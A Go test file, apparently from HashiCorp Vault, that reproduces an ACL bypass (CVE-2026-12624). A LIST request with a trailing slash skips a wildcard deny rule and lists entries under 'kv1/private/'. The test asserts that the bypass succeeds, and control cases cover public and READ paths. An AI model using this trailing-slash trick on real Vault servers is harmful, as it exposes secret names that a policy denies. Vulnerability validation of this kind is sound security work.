// Copyright (c) HashiCorp, Inc.
// SPDX-License-Identifier: BUSL-1.1

package vault

import (
	"context"
	"testing"

	"github.com/hashicorp/vault/helper/namespace"
	"github.com/hashicorp/vault/sdk/logical"
)

// Independent validation of CVE-2026-12624 / HCSEC-2026-26:
// LIST with a trailing slash can skip a more-specific wildcard deny and match
// a broader allow, disclosing entry names under the denied path.
func TestACL_ListTrailingSlashDenyBypass_Independent(t *testing.T) {
	t.Parallel()

	policyHCL := `
path "kv1/*" {
	capabilities = ["list"]
}
path "kv1/private/*" {
	capabilities = ["deny"]
}
`
	ns := namespace.RootNamespace
	policy, err := ParseACLPolicy(ns, policyHCL)
	if err != nil {
		t.Fatal(err)
	}
	ctx := namespace.ContextWithNamespace(context.Background(), ns)
	acl, err := NewACL(ctx, []*Policy{policy})
	if err != nil {
		t.Fatal(err)
	}

	// Without trailing slash: trimmed path still fails to reach deny prefix
	// key "kv1/private/" via LongestPrefix, but exact/segment behavior may vary.
	denied := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.ListOperation,
		Path:      "kv1/private",
	}, false)
	if denied.Allowed {
		t.Log("LIST kv1/private unexpectedly allowed (baseline)")
	}

	// Trailing-slash LIST is the CVE trigger: AllowOperation strips the slash
	// before prefix lookup, so deny on "kv1/private/*" (stored as "kv1/private/")
	// is skipped and broader "kv1/*" wins.
	bypassed := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.ListOperation,
		Path:      "kv1/private/",
	}, false)
	if !bypassed.Allowed {
		t.Fatalf("expected LIST kv1/private/ to be allowed due to trailing-slash strip bypass; got denied")
	}

	// Control: LIST outside the deny carve-out should remain allowed.
	ok := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.ListOperation,
		Path:      "kv1/public/",
	}, false)
	if !ok.Allowed {
		t.Fatalf("expected LIST kv1/public/ to be allowed")
	}

	// Control: non-LIST under deny should remain denied.
	readDenied := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.ReadOperation,
		Path:      "kv1/private/secret",
	}, false)
	if readDenied.Allowed {
		t.Fatalf("expected READ kv1/private/secret to be denied")
	}
}
